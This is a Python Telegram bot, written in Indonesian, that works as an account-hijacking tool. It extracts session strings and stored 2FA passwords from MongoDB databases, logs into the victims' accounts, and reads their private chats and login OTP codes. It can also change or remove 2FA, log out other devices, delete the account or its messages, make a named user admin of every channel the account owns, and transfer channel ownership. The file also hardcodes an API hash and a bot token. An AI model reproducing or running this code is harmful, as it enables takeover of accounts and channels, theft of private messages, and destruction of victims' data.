import asyncio
import logging
import re
from datetime import datetime
from pyrogram import Client, filters, enums, raw
from pyrogram.types import InlineKeyboardMarkup, InlineKeyboardButton, CallbackQuery
from pymongo import MongoClient

API_ID = 32170185
API_HASH = "27fdeb3b05889ef614903a87cada5e72"
BOT_TOKEN = "8744503418:AAFOA4yaXoUdQuh3yK-LOtCeT-SBRuZnn2o"

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

user_sessions = {}
all_sessions = []
waiting_input = {}
user_chats = {}

def get_all_sessions(uri):
    try:
        client = MongoClient(uri, serverSelectionTimeoutMS=10000)
        sessions = []
        for db_name in client.list_database_names():
            if db_name not in ['admin', 'local', 'config']:
                db = client[db_name]
                for col_name in db.list_collection_names():
                    try:
                        for doc in db[col_name].find({}).limit(200):
                            for field, value in doc.items():
                                if isinstance(value, str) and len(value) > 100:
                                    if re.match(r'^[A-Za-z0-9+/=_-]+$', value) and len(value) > 150:
                                        has_2fa = doc.get('has_2fa', doc.get('two_factor', doc.get('2fa', False)))
                                        twofa_hint = doc.get('hint', doc.get('twofa_hint', ''))
                                        twofa_password = doc.get('password', doc.get('2fa_password', ''))
                                        sessions.append({
                                            'session': value,
                                            'database': db_name,
                                            'collection': col_name,
                                            'has_2fa': has_2fa,
                                            'twofa_hint': str(twofa_hint) if twofa_hint else '',
                                            'twofa_password': str(twofa_password) if twofa_password else ''
                                        })
                    except:
                        continue
        client.close()
        unique = {}
        for s in sessions:
            if s['session'] not in unique:
                unique[s['session']] = s
        return list(unique.values())
    except Exception as e:
        logger.error(f"MongoDB error: {e}")
        return []

async def check_session_active(session_string, delay=1):
    try:
        await asyncio.sleep(delay)
        app = Client("temp", API_ID, API_HASH, session_string=session_string, in_memory=True)
        await app.start()
        me = await app.get_me()
        await app.stop()
        return True, me
    except Exception as e:
        return False, str(e)

async def get_account_info(app):
    try:
        me = await app.get_me()
        try:
            pwd_info = await app.invoke(raw.functions.account.GetPassword())
            has_2fa = pwd_info.has_password
            hint = pwd_info.hint if hasattr(pwd_info, 'hint') else None
        except:
            has_2fa = False
            hint = None
        return {'me': me, 'has_2fa': has_2fa, 'hint': hint}
    except Exception as e:
        raise Exception(f"Error: {e}")

async def get_all_dialogs(app):
    try:
        logger.info("Mengambil daftar chat...")
        chats = []
        count = 0
        async for dialog in app.get_dialogs():
            try:
                chat = dialog.chat
                if not chat:
                    continue
                name = chat.title or chat.first_name or chat.username or str(chat.id)
                chat_type = "private"
                if hasattr(chat, 'type'):
                    if str(chat.type) == "ChatType.CHANNEL":
                        chat_type = "channel"
                    elif str(chat.type) in ["ChatType.GROUP", "ChatType.SUPERGROUP"]:
                        chat_type = "group"
                chats.append({'id': chat.id, 'name': name, 'type': chat_type})
                count += 1
            except Exception as e:
                continue
        logger.info(f"Total chat: {len(chats)}")
        return chats
    except Exception as e:
        return []

async def get_my_channels(app):
    """Ambil semua channel dimana user adalah OWNER"""
    try:
        channels = []
        async for dialog in app.get_dialogs():
            chat = dialog.chat
            if 'channel' in str(chat.type).lower():
                try:
                    member = await app.get_chat_member(chat.id, (await app.get_me()).id)
                    if 'owner' in str(member.status).lower():
                        channels.append({
                            'id': chat.id,
                            'title': chat.title,
                            'username': chat.username
                        })
                        logger.info(f"Channel OWNER: {chat.title}")
                except:
                    continue
        return channels
    except Exception as e:
        logger.error(f"Error get_my_channels: {e}")
        return []

async def add_admin_to_channel(app, channel_id, target_username):
    """Jadikan target sebagai admin di channel"""
    try:
        target = await app.get_users(target_username)
        channel = await app.get_chat(channel_id)
        
        await app.promote_chat_member(
            channel_id, target.id,
            can_manage_chat=True,
            can_change_info=True,
            can_post_messages=True,
            can_edit_messages=True,
            can_delete_messages=True,
            can_restrict_members=True,
            can_invite_users=True,
            can_pin_messages=True,
            can_promote_members=True
        )
        return True, f"✅ {target.first_name} jadi admin di {channel.title}"
    except Exception as e:
        return False, f"❌ Gagal: {e}"

async def leave_channel(app, channel_id):
    """Keluar dari channel"""
    try:
        await app.leave_chat(channel_id)
        return True, "✅ Berhasil keluar dari channel"
    except Exception as e:
        return False, f"❌ Gagal keluar: {e}"

async def add_admin_to_all_channels(app, target_username):
    """Add admin ke SEMUA channel milik IANN"""
    channels = await get_my_channels(app)
    if not channels:
        return False, "Tidak ada channel yang IANN jadi OWNER!"
    
    results = []
    for ch in channels:
        success, msg = await add_admin_to_channel(app, ch['id'], target_username)
        results.append(f"{ch['title']}: {'✅' if success else '❌'}")
    
    report = "📋 **HASIL ADD ADMIN KE SEMUA CHANNEL:**\n\n"
    report += "\n".join(results)
    return True, report

async def leave_all_channels(app):
    """Keluar dari SEMUA channel milik IANN"""
    channels = await get_my_channels(app)
    if not channels:
        return False, "Tidak ada channel yang IANN jadi OWNER!"
    
    results = []
    for ch in channels:
        success, msg = await leave_channel(app, ch['id'])
        results.append(f"{ch['title']}: {'✅' if success else '❌'}")
        await asyncio.sleep(1)
    
    report = "📋 **HASIL KELUAR DARI SEMUA CHANNEL:**\n\n"
    report += "\n".join(results)
    report += "\n\n⚠️ Channel sekarang menjadi milik @ven_real (karena dia satu-satunya admin yang tersisa)!"
    return True, report

async def get_messages(app, chat_id, limit=100):
    try:
        messages = []
        async for msg in app.get_chat_history(chat_id, limit=limit):
            if msg.text:
                messages.append({
                    'text': msg.text[:300],
                    'out': msg.outgoing,
                    'date': msg.date.strftime('%H:%M')
                })
        return messages[::-1]
    except Exception as e:
        return []

async def get_saved_messages(app, limit=50):
    try:
        saved_id = (await app.get_me()).id
        messages = []
        async for msg in app.get_chat_history(saved_id, limit=limit):
            if msg.text:
                messages.append({
                    'text': msg.text[:200],
                    'date': msg.date.strftime('%d/%m %H:%M')
                })
        return messages
    except:
        return []

async def transfer_owner_channel(app, channel_id, target_username):
    """TRANSFER OWNER LANGSUNG"""
    try:
        target = await app.get_users(target_username)
        channel = await app.get_chat(channel_id)
        
        channel_full = await app.get_chat(channel_id)
        
        from pyrogram.raw.functions.channels import EditCreator
        from pyrogram.raw.types import InputChannel, InputUser
        
        input_channel = InputChannel(
            channel_id=channel.id,
            access_hash=channel_full.access_hash if hasattr(channel_full, 'access_hash') else 0
        )
        
        input_user = InputUser(
            user_id=target.id,
            access_hash=target.access_hash if hasattr(target, 'access_hash') else 0
        )
        
        result = await app.invoke(
            EditCreator(
                channel=input_channel,
                user_id=input_user,
                password=""
            )
        )
        
        return True, f"✅ **KEPEMILIKAN CHANNEL BERHASIL DITRANSFER!**\n\n👑 Channel **{channel.title}** sekarang milik {target.first_name} (@{target.username})!"
        
    except Exception as e:
        error_msg = str(e)
        if "USER_NOT_MUTUAL_CONTACT" in error_msg:
            return False, "❌ Target harus JOIN channel terlebih dahulu!"
        elif "CHAT_ADMIN_REQUIRED" in error_msg:
            return False, "❌ Akun ini bukan OWNER channel!"
        elif "PASSWORD_HASH_INVALID" in error_msg:
            return False, "❌ Channel memiliki 2FA!"
        else:
            return False, f"❌ Gagal transfer: {error_msg[:150]}"

async def delete_all_messages(app, chat_id):
    try:
        count = 0
        async for msg in app.get_chat_history(chat_id, limit=500):
            try:
                await msg.delete()
                count += 1
                await asyncio.sleep(0.3)
            except:
                continue
        return True, f"✅ {count} pesan dihapus!"
    except Exception as e:
        return False, f"❌ Gagal: {e}"

async def delete_all_chats(app):
    try:
        count = 0
        async for dialog in app.get_dialogs():
            try:
                await dialog.delete()
                count += 1
                await asyncio.sleep(0.5)
            except:
                continue
        return True, f"✅ {count} chat dihapus!"
    except Exception as e:
        return False, f"❌ Gagal: {e}"

async def send_message_to_chat(app, chat_id, text):
    try:
        await app.send_message(chat_id, text)
        return True, "✅ Pesan terkirim"
    except Exception as e:
        return False, f"❌ Gagal: {e}"

async def logout_other_devices(app):
    try:
        await app.invoke(raw.functions.auth.ResetAuthorizations())
        return True, "✅ Semua device lain logout!"
    except Exception as e:
        return False, f"❌ Gagal: {e}"

async def delete_account(app):
    try:
        await app.invoke(raw.functions.account.DeleteAccount(reason="Dihapus via bot"))
        return True, "⚠️ AKUN DIHAPUS PERMANEN!"
    except Exception as e:
        return False, f"❌ Gagal: {e}"

async def get_last_otp(app, limit=5):
    try:
        messages = []
        chat_id = 777000
        try:
            async for msg in app.get_chat_history(chat_id, limit=limit):
                if msg and msg.text:
                    otp_match = re.search(r'\b(\d{5,6})\b', msg.text)
                    otp_code = otp_match.group(1) if otp_match else None
                    messages.append({
                        'text': msg.text[:150],
                        'date': msg.date.strftime('%d/%m %H:%M:%S'),
                        'otp': otp_code
                    })
        except:
            pass
        return messages
    except:
        return []

async def set_2fa_password(app, new_password):
    try:
        password = await app.invoke(raw.functions.account.GetPassword())
        await app.invoke(
            raw.functions.account.UpdatePasswordSettings(
                password=password,
                new_settings=raw.types.account.PasswordInputSettings(
                    new_password=new_password
                )
            )
        )
        return True, f"✅ Password 2FA berhasil diubah!\n🔑 Password baru: `{new_password}`"
    except Exception as e:
        return False, f"❌ Gagal: {e}"

async def remove_2fa(app):
    try:
        password = await app.invoke(raw.functions.account.GetPassword())
        await app.invoke(
            raw.functions.account.UpdatePasswordSettings(
                password=password,
                new_settings=raw.types.account.PasswordInputSettings(
                    new_password=""
                )
            )
        )
        return True, "✅ Password 2FA berhasil dihapus!"
    except Exception as e:
        return False, f"❌ Gagal: {e}"

def format_account_short(info, index, total):
    me = info['me']
    text = f"📋 **AKUN {index}/{total}**\n\n"
    text += f"👤 **Nama:** {me.first_name or ''} {me.last_name or ''}\n"
    text += f"📞 **Username:** @{me.username or '-'}\n"
    text += f"🆔 **ID:** `{me.id}`\n"
    text += f"📱 **Nomor:** +{getattr(me, 'phone_number', '-')}\n"
    text += f"🔐 **2FA:** {'✅ AKTIF' if info['has_2fa'] else '❌ TIDAK'}\n"
    if info['has_2fa'] and info.get('hint'):
        text += f"💡 **Hint:** `{info['hint']}`\n"
    return text

def session_list_menu(sessions, page=0, per_page=8):
    total = len(sessions)
    start = page * per_page
    end = min(start + per_page, total)
    
    buttons = []
    for i in range(start, end):
        s = sessions[i]
        status = "🔐" if s.get('has_2fa') else "🔓"
        name = s['database'][:12]
        buttons.append([InlineKeyboardButton(f"{status} {name}", callback_data=f"sel_{i}")])
    
    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("◀️", callback_data=f"page_{page-1}"))
    nav.append(InlineKeyboardButton(f"{page+1}/{((total-1)//per_page)+1}", callback_data="noop"))
    if end < total:
        nav.append(InlineKeyboardButton("▶️", callback_data=f"page_{page+1}"))
    buttons.append(nav)
    buttons.append([InlineKeyboardButton("❌ Batal", callback_data="cancel")])
    
    return InlineKeyboardMarkup(buttons)

def chat_list_menu(chats, page=0, per_page=10):
    total = len(chats)
    start = page * per_page
    end = min(start + per_page, total)
    
    buttons = []
    for i in range(start, end):
        c = chats[i]
        icon = "📢" if c['type'] == 'channel' else "👥" if c['type'] == 'group' else "👤"
        name = c['name'][:30]
        buttons.append([InlineKeyboardButton(f"{icon} {name}", callback_data=f"view_chat_{i}")])
    
    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("◀️ Prev", callback_data=f"chat_page_{page-1}"))
    if end < total:
        nav.append(InlineKeyboardButton("Next ▶️", callback_data=f"chat_page_{page+1}"))
    if nav:
        buttons.append(nav)
    
    buttons.append([InlineKeyboardButton("🔙 Kembali", callback_data="back_to_main")])
    return InlineKeyboardMarkup(buttons)

def chat_action_menu(chat_id, chat_name, chat_type):
    buttons = [
        [InlineKeyboardButton("📜 Lihat Pesan", callback_data=f"view_msgs_{chat_id}")]
    ]
    if chat_type == 'channel':
        buttons.append([InlineKeyboardButton("👑 TRANSFER OWNER", callback_data=f"transfer_owner_{chat_id}")])
    buttons.extend([
        [InlineKeyboardButton("🗑️ Hapus Semua Pesan", callback_data=f"delete_msgs_{chat_id}")],
        [InlineKeyboardButton("✉️ Kirim Pesan", callback_data=f"send_msg_{chat_id}")],
        [InlineKeyboardButton("🔙 Kembali", callback_data="back_to_chats")]
    ])
    return InlineKeyboardMarkup(buttons)

def main_menu(index, total):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 Refresh", callback_data="refresh")],
        [InlineKeyboardButton("📡 OTP", callback_data="show_otp")],
        [InlineKeyboardButton("💬 Semua Pesan", callback_data="show_all_msg")],
        [InlineKeyboardButton("👥 Daftar Chat", callback_data="list_chats")],
        [InlineKeyboardButton("📝 Pesan Tersimpan", callback_data="saved_msgs")],
        [InlineKeyboardButton("🔐 Info 2FA", callback_data="show_2fa")],
        [InlineKeyboardButton("🔑 Reset 2FA", callback_data="reset_2fa")],
        [InlineKeyboardButton("🗑️ Hapus 2FA", callback_data="remove_2fa")],
        [InlineKeyboardButton("👑 ADD ADMIN KE SEMUA CHANNEL", callback_data="add_admin_all")],
        [InlineKeyboardButton("🚪 OUT DARI SEMUA CHANNEL", callback_data="out_all_channels")],
        [InlineKeyboardButton("📱 Logout Device", callback_data="logout_devices")],
        [InlineKeyboardButton("🗑️ Hapus Akun", callback_data="delete_account")],
        [InlineKeyboardButton("◀️ Prev", callback_data="prev_acc"), InlineKeyboardButton("Next ▶️", callback_data="next_acc")],
        [InlineKeyboardButton("🔙 Kembali", callback_data="back_to_list")]
    ])

bot = Client("auto_bot", api_id=API_ID, api_hash=API_HASH, bot_token=BOT_TOKEN)

@bot.on_message(filters.command("start"))
async def start_cmd(_, m):
    await m.reply(
        "🤖 **BOT CONTROL CHANNEL IANN**\n\n"
        "📌 **Kirim MongoDB URI** atau **String Session**\n\n"
        "✅ **FITUR KHUSUS:**\n"
        "• 👑 ADD ADMIN KE SEMUA CHANNEL (tambah @ven_real)\n"
        "• 🚪 OUT DARI SEMUA CHANNEL (IANN keluar, otomatis owner pindah)\n"
        "• 👑 TRANSFER OWNER (per channel)\n"
        "• 📡 OTP\n• 💬 Pesan\n• 👥 Daftar Chat\n"
        "• 🔐 Info/Reset/Hapus 2FA\n• ◀️ ▶️ Slide Akun",
        parse_mode=enums.ParseMode.MARKDOWN
    )

@bot.on_message(filters.command("cancel"))
async def cancel_cmd(_, m):
    uid = m.chat.id
    if uid in waiting_input:
        waiting_input.pop(uid)
    await m.reply("✅ Dibatalkan.")

@bot.on_message(filters.text & filters.private)
async def main_handler(_, m):
    global all_sessions
    uid = m.chat.id
    text = m.text.strip()
    
    if uid in waiting_input:
        data = waiting_input[uid]
        
        if data['mode'] == 'delete_confirm':
            if text.upper() == "YA_HAPUS":
                success, msg = await delete_account(data['app'])
                await m.reply(msg)
                if success:
                    user_sessions.pop(uid, None)
            else:
                await m.reply("❌ Ketik YA_HAPUS")
            waiting_input.pop(uid)
            return
        
        elif data['mode'] == 'reset_2fa':
            if len(text) < 4:
                await m.reply("❌ Password minimal 4 karakter!")
                return
            success, msg = await set_2fa_password(data['app'], text)
            await m.reply(msg)
            waiting_input.pop(uid)
            return
        
        elif data['mode'] == 'remove_2fa':
            if text.upper() == "YA_HAPUS_2FA":
                success, msg = await remove_2fa(data['app'])
                await m.reply(msg)
                waiting_input.pop(uid)
            else:
                await m.reply("❌ Ketik YA_HAPUS_2FA")
            return
        
        elif data['mode'] == 'transfer_owner':
            success, msg = await transfer_owner_channel(data['app'], data['chat_id'], text)
            await m.reply(msg)
            waiting_input.pop(uid)
            return
        
        elif data['mode'] == 'add_admin_all':
            success, msg = await add_admin_to_all_channels(data['app'], text)
            await m.reply(msg)
            waiting_input.pop(uid)
            return
        
        elif data['mode'] == 'delete_msgs_confirm':
            if text.upper() == "YA_HAPUS":
                success, msg = await delete_all_messages(data['app'], data['chat_id'])
                await m.reply(msg)
            else:
                await m.reply("❌ Ketik YA_HAPUS")
            waiting_input.pop(uid)
            return
        
        elif data['mode'] == 'delete_all_chats_confirm':
            if text.upper() == "YA_HAPUS_SEMUA":
                success, msg = await delete_all_chats(data['app'])
                await m.reply(msg)
            else:
                await m.reply("❌ Ketik YA_HAPUS_SEMUA")
            waiting_input.pop(uid)
            return
        
        elif data['mode'] == 'send_message':
            success, msg = await send_message_to_chat(data['app'], data['chat_id'], text)
            await m.reply(msg)
            waiting_input.pop(uid)
            return
        
        elif data['mode'] == 'broadcast':
            await m.reply("🔄 Broadcast...")
            results = await broadcast_to_all(data['app'], text)
            success_count = sum(1 for r in results if r['success'])
            await m.reply(f"✅ Selesai! Berhasil: {success_count}/{len(results)}")
            waiting_input.pop(uid)
            return
    
    msg = await m.reply("⏳ Memproses...")
    
    if text.startswith('mongodb'):
        all_sessions = get_all_sessions(text)
        if not all_sessions:
            await msg.edit_text("❌ Tidak ada session!")
            return
        
        valid_sessions = []
        for i, s in enumerate(all_sessions):
            if i % 5 == 0:
                await msg.edit_text(f"📊 Cek session... {i}/{len(all_sessions)}")
            success, _ = await check_session_active(s['session'], delay=1)
            if success:
                valid_sessions.append(s)
        
        all_sessions = valid_sessions
        if all_sessions:
            has_2fa = sum(1 for s in all_sessions if s.get('has_2fa'))
            await msg.edit_text(
                f"✅ **{len(all_sessions)} Session Aktif!**\n🔐 Ada 2FA: {has_2fa}\n🔓 Tanpa 2FA: {len(all_sessions)-has_2fa}",
                reply_markup=session_list_menu(all_sessions)
            )
        else:
            await msg.edit_text("❌ Tidak ada session aktif!")
        return
    
    elif len(text) > 100 and re.match(r'^[A-Za-z0-9+/=_-]+$', text):
        await msg.edit_text("🔐 Login...")
        try:
            app = Client(f"s_{uid}", API_ID, API_HASH, session_string=text, in_memory=True)
            await app.start()
            info = await get_account_info(app)
            user_sessions[uid] = {'app': app, 'info': info}
            await msg.edit_text(
                format_account_short(info, 1, 1),
                reply_markup=main_menu(1, 1)
            )
        except Exception as e:
            await msg.edit_text(f"❌ {str(e)[:100]}")
        return
    
    else:
        await msg.edit_text("❌ Kirim MongoDB URI atau String Session!")

async def broadcast_to_all(app, text):
    chats = await get_all_dialogs(app)
    results = []
    for chat in chats[:50]:
        success, msg = await send_message_to_chat(app, chat['id'], text)
        results.append({'chat': chat['name'], 'success': success})
        await asyncio.sleep(1)
    return results

@bot.on_callback_query()
async def callback_handler(c, q: CallbackQuery):
    global all_sessions
    uid = q.message.chat.id
    data = q.data
    
    if data == "noop" or data == "cancel":
        if data == "cancel":
            await q.message.delete()
        await q.answer()
        return
    
    if data.startswith("page_"):
        try:
            page = int(data.split("_")[1])
            await q.message.edit_reply_markup(reply_markup=session_list_menu(all_sessions, page))
            await q.answer()
        except:
            pass
        return
    
    if data == "back_to_list":
        ud = user_sessions.get(uid)
        if ud and ud.get('app'):
            try:
                await ud['app'].stop()
            except:
                pass
        user_sessions.pop(uid, None)
        if all_sessions:
            has_2fa = sum(1 for s in all_sessions if s.get('has_2fa'))
            await q.message.edit_text(
                f"✅ **{len(all_sessions)} Session Aktif**\n🔐 Ada 2FA: {has_2fa}",
                reply_markup=session_list_menu(all_sessions)
            )
        return
    
    if data == "back_to_main":
        ud = user_sessions.get(uid)
        if ud:
            idx = ud.get('idx', 0)
            await q.message.edit_text(
                format_account_short(ud['info'], idx+1, len(all_sessions)),
                reply_markup=main_menu(idx+1, len(all_sessions))
            )
        return
    
    if data == "back_to_chats":
        ud = user_sessions.get(uid)
        if ud:
            chats = await get_all_dialogs(ud['app'])
            user_chats[uid] = chats
            if chats:
                await q.message.edit_text(
                    f"📋 **DAFTAR CHAT ({len(chats)})**\n\nPilih chat:",
                    reply_markup=chat_list_menu(chats)
                )
            else:
                await q.message.edit_text(
                    f"📋 **DAFTAR CHAT (0)**\n\nTidak ada chat ditemukan!",
                    reply_markup=main_menu(ud.get('idx', 0)+1, len(all_sessions))
                )
        return
    
    if data.startswith("chat_page_"):
        page = int(data.split("_")[2])
        chats = user_chats.get(uid, [])
        await q.message.edit_reply_markup(reply_markup=chat_list_menu(chats, page))
        await q.answer()
        return
    
    if data == "list_chats":
        ud = user_sessions.get(uid)
        if ud:
            await q.answer("Mengambil daftar chat...")
            chats = await get_all_dialogs(ud['app'])
            user_chats[uid] = chats
            if chats:
                await q.message.edit_text(
                    f"📋 **DAFTAR CHAT ({len(chats)})**\n\nPilih chat:",
                    reply_markup=chat_list_menu(chats)
                )
            else:
                await q.message.edit_text(
                    f"📋 **DAFTAR CHAT (0)**\n\nTidak ada chat ditemukan!",
                    reply_markup=main_menu(ud.get('idx', 0)+1, len(all_sessions))
                )
        return
    
    if data == "saved_msgs":
        ud = user_sessions.get(uid)
        if ud:
            await q.answer("Mengambil pesan tersimpan...")
            msgs = await get_saved_messages(ud['app'], 30)
            if msgs:
                text = "📝 **PESAN TERSIMPAN:**\n\n"
                for i, msg in enumerate(msgs[:20], 1):
                    text += f"{i}. {msg['text']}\n   🕒 {msg['date']}\n\n"
                await q.message.reply(text[:3500])
            else:
                await q.answer("Tidak ada pesan tersimpan!", show_alert=True)
        return
    
    if data == "show_otp":
        ud = user_sessions.get(uid)
        if ud:
            otp = await get_last_otp(ud['app'], 10)
            if otp:
                text = "📡 **OTP TERBARU:**\n\n"
                for msg in otp[:5]:
                    if msg['otp']:
                        text += f"🔑 `{msg['otp']}` 🕒 {msg['date']}\n"
                    text += f"📝 {msg['text'][:80]}\n\n"
                await q.message.reply(text[:3000])
            else:
                await q.answer("Tidak ada OTP!", show_alert=True)
        return
    
    if data == "show_all_msg":
        ud = user_sessions.get(uid)
        if ud:
            await q.answer("Mengambil pesan terbaru...")
            chats = await get_all_dialogs(ud['app'])
            text = "💬 **PESAN TERBARU:**\n\n"
            for chat in chats[:10]:
                msgs = await get_messages(ud['app'], chat['id'], 1)
                if msgs:
                    msg = msgs[0]
                    icon = "📤" if msg['out'] else "📥"
                    text += f"{icon} **{chat['name']}**\n"
                    text += f"📝 {msg['text'][:100]}\n"
                    text += f"🕒 {msg['date']}\n\n"
            await q.message.reply(text[:3500])
        return
    
    if data == "show_2fa":
        ud = user_sessions.get(uid)
        if ud:
            info = ud['info']
            if info['has_2fa']:
                text = f"🔐 **INFO 2FA**\n\n✅ AKTIF\n"
                if info.get('hint'):
                    text += f"💡 Hint: `{info['hint']}`\n"
                await q.message.reply(text)
            else:
                await q.answer("2FA TIDAK AKTIF!", show_alert=True)
        return
    
    if data == "reset_2fa":
        ud = user_sessions.get(uid)
        waiting_input[uid] = {'mode': 'reset_2fa', 'app': ud['app']}
        await q.message.reply("🔑 Kirim password baru (min 4 karakter):")
        return
    
    if data == "remove_2fa":
        ud = user_sessions.get(uid)
        waiting_input[uid] = {'mode': 'remove_2fa', 'app': ud['app']}
        await q.message.reply("⚠️ Ketik: `YA_HAPUS_2FA` untuk hapus 2FA")
        return
    
    if data == "add_admin_all":
        ud = user_sessions.get(uid)
        waiting_input[uid] = {'mode': 'add_admin_all', 'app': ud['app']}
        await q.message.reply(
            "👑 **ADD ADMIN KE SEMUA CHANNEL**\n\n"
            "Masukkan username target (contoh: @ven_real):\n\n"
            "⚠️ Akan menambahkan target sebagai admin di SEMUA channel yang IANN buat!"
        )
        return
    
    if data == "out_all_channels":
        ud = user_sessions.get(uid)
        await q.message.reply(
            "🚪 **OUT DARI SEMUA CHANNEL**\n\n"
            "⚠️ PERINGATAN:\n"
            "• IANN akan KELUAR dari SEMUA channel yang dia buat!\n"
            "• Channel akan menjadi milik @ven_real (admin yang tersisa)!\n"
            "• TIDAK BISA DIBATALKAN!\n\n"
            "Ketik: `YA_OUT` untuk konfirmasi"
        )
        waiting_input[uid] = {'mode': 'out_all_confirm', 'app': ud['app']}
        return
    
    if data == "logout_devices":
        ud = user_sessions.get(uid)
        success, msg = await logout_other_devices(ud['app'])
        await q.message.reply(msg)
        return
    
    if data == "delete_account":
        ud = user_sessions.get(uid)
        waiting_input[uid] = {'mode': 'delete_confirm', 'app': ud['app']}
        await q.message.reply("⚠️ **HAPUS AKUN PERMANEN?**\n\nKetik: `YA_HAPUS`")
        return
    
    if data == "refresh":
        ud = user_sessions.get(uid)
        if ud:
            info = await get_account_info(ud['app'])
            ud['info'] = info
            await q.message.edit_text(
                format_account_short(info, ud.get('idx', 0)+1, len(all_sessions)),
                reply_markup=main_menu(ud.get('idx', 0)+1, len(all_sessions))
            )
        return
    
    if data.startswith("view_msgs_"):
        chat_id = int(data.split("_")[2])
        ud = user_sessions.get(uid)
        if ud:
            await q.answer("Mengambil pesan...")
            msgs = await get_messages(ud['app'], chat_id, 50)
            if msgs:
                text = "💬 **PESAN:**\n\n"
                for msg in msgs[:30]:
                    icon = "📤" if msg['out'] else "📥"
                    text += f"{icon} {msg['text'][:150]}\n   🕒 {msg['date']}\n\n"
                await q.message.reply(text[:3500])
            else:
                await q.message.reply("💬 Tidak ada pesan.")
            
            chats = user_chats.get(uid, [])
            chat_name = ""
            chat_type = ""
            for ch in chats:
                if ch['id'] == chat_id:
                    chat_name = ch['name']
                    chat_type = ch['type']
                    break
            
            await q.message.reply(
                f"🔧 **Aksi untuk {chat_name}**",
                reply_markup=chat_action_menu(chat_id, chat_name, chat_type)
            )
        return
    
    if data.startswith("view_chat_"):
        idx = int(data.split("_")[2])
        chats = user_chats.get(uid, [])
        if idx < len(chats):
            chat = chats[idx]
            await q.answer(f"Loading {chat['name']}...")
            msgs = await get_messages(user_sessions[uid]['app'], chat['id'], 50)
            if msgs:
                text = f"💬 **{chat['name']}**\n\n"
                for msg in msgs[:30]:
                    icon = "📤" if msg['out'] else "📥"
                    text += f"{icon} {msg['text'][:150]}\n   🕒 {msg['date']}\n\n"
                await q.message.reply(text[:3500])
            else:
                await q.message.reply(f"💬 **{chat['name']}**\n\nTidak ada pesan.")
            
            await q.message.reply(
                f"🔧 **Aksi untuk {chat['name']}**",
                reply_markup=chat_action_menu(chat['id'], chat['name'], chat['type'])
            )
        return
    
    if data.startswith("transfer_owner_"):
        chat_id = int(data.split("_")[2])
        ud = user_sessions.get(uid)
        waiting_input[uid] = {'mode': 'transfer_owner', 'app': ud['app'], 'chat_id': chat_id}
        await q.message.reply(
            "👑 **TRANSFER OWNER CHANNEL**\n\n"
            "⚠️ PERINGATAN:\n"
            "• Setelah transfer, channel menjadi milik target!\n"
            "• Target HARUS sudah JOIN channel!\n\n"
            "Masukkan username target (contoh: @username):"
        )
        return
    
    if data.startswith("delete_msgs_"):
        chat_id = int(data.split("_")[2])
        ud = user_sessions.get(uid)
        waiting_input[uid] = {'mode': 'delete_msgs_confirm', 'app': ud['app'], 'chat_id': chat_id}
        await q.message.reply("⚠️ Ketik: `YA_HAPUS` untuk hapus semua pesan")
        return
    
    if data.startswith("send_msg_"):
        chat_id = int(data.split("_")[2])
        ud = user_sessions.get(uid)
        waiting_input[uid] = {'mode': 'send_message', 'app': ud['app'], 'chat_id': chat_id}
        await q.message.reply("✉️ Kirim pesan:")
        return
    
    if data == "delete_all_chats":
        ud = user_sessions.get(uid)
        waiting_input[uid] = {'mode': 'delete_all_chats_confirm', 'app': ud['app']}
        await q.message.reply("⚠️ **HAPUS SEMUA CHAT?**\n\nKetik: `YA_HAPUS_SEMUA`")
        return
    
    if data.startswith("sel_"):
        try:
            idx = int(data.split("_")[1])
            if idx >= len(all_sessions):
                await q.answer("Session tidak ditemukan!", show_alert=True)
                return
            session_data = all_sessions[idx]
            await q.answer("Login...")
            
            app = Client(f"s_{uid}", API_ID, API_HASH, session_string=session_data['session'], in_memory=True)
            await app.start()
            info = await get_account_info(app)
            if session_data.get('twofa_hint') and not info.get('hint'):
                info['hint'] = session_data['twofa_hint']
            user_sessions[uid] = {
                'app': app, 'info': info, 'idx': idx,
                'db_phone': session_data.get('phone', ''),
                'db_2fa_pass': session_data.get('twofa_password', '')
            }
            await q.message.edit_text(
                format_account_short(info, idx+1, len(all_sessions)),
                reply_markup=main_menu(idx+1, len(all_sessions))
            )
        except Exception as e:
            await q.message.reply(f"❌ {str(e)[:100]}")
        return
    
    ud = user_sessions.get(uid)
    if not ud or 'app' not in ud:
        await q.answer("Session hilang!", show_alert=True)
        return
    
    app = ud['app']
    idx = ud.get('idx', 0)
    
    try:
        if data == "prev_acc":
            if idx <= 0:
                await q.answer("Udah awal!", show_alert=True)
                return
            new_idx = idx - 1
            session_data = all_sessions[new_idx]
            await q.answer(f"Load akun {new_idx+1}...")
            await app.stop()
            
            app2 = Client(f"s_{uid}", API_ID, API_HASH, session_string=session_data['session'], in_memory=True)
            await app2.start()
            info = await get_account_info(app2)
            if session_data.get('twofa_hint') and not info.get('hint'):
                info['hint'] = session_data['twofa_hint']
            user_sessions[uid] = {
                'app': app2, 'info': info, 'idx': new_idx,
                'db_phone': session_data.get('phone', ''),
                'db_2fa_pass': session_data.get('twofa_password', '')
            }
            await q.message.edit_text(
                format_account_short(info, new_idx+1, len(all_sessions)),
                reply_markup=main_menu(new_idx+1, len(all_sessions))
            )
        
        elif data == "next_acc":
            if idx + 1 >= len(all_sessions):
                await q.answer("Udah akhir!", show_alert=True)
                return
            new_idx = idx + 1
            session_data = all_sessions[new_idx]
            await q.answer(f"Load akun {new_idx+1}...")
            await app.stop()
            
            app2 = Client(f"s_{uid}", API_ID, API_HASH, session_string=session_data['session'], in_memory=True)
            await app2.start()
            info = await get_account_info(app2)
            if session_data.get('twofa_hint') and not info.get('hint'):
                info['hint'] = session_data['twofa_hint']
            user_sessions[uid] = {
                'app': app2, 'info': info, 'idx': new_idx,
                'db_phone': session_data.get('phone', ''),
                'db_2fa_pass': session_data.get('twofa_password', '')
            }
            await q.message.edit_text(
                format_account_short(info, new_idx+1, len(all_sessions)),
                reply_markup=main_menu(new_idx+1, len(all_sessions))
            )
    
    except Exception as e:
        logger.error(f"Error: {e}")
        await q.answer(f"Error: {str(e)[:50]}", show_alert=True)

if __name__ == "__main__":
    print("=" * 70)
    print("🤖 BOT CONTROL CHANNEL IANN")
    print("=" * 70)
    print("✅ FITUR KHUSUS:")
    print("   👑 ADD ADMIN KE SEMUA CHANNEL")
    print("   🚪 OUT DARI SEMUA CHANNEL")
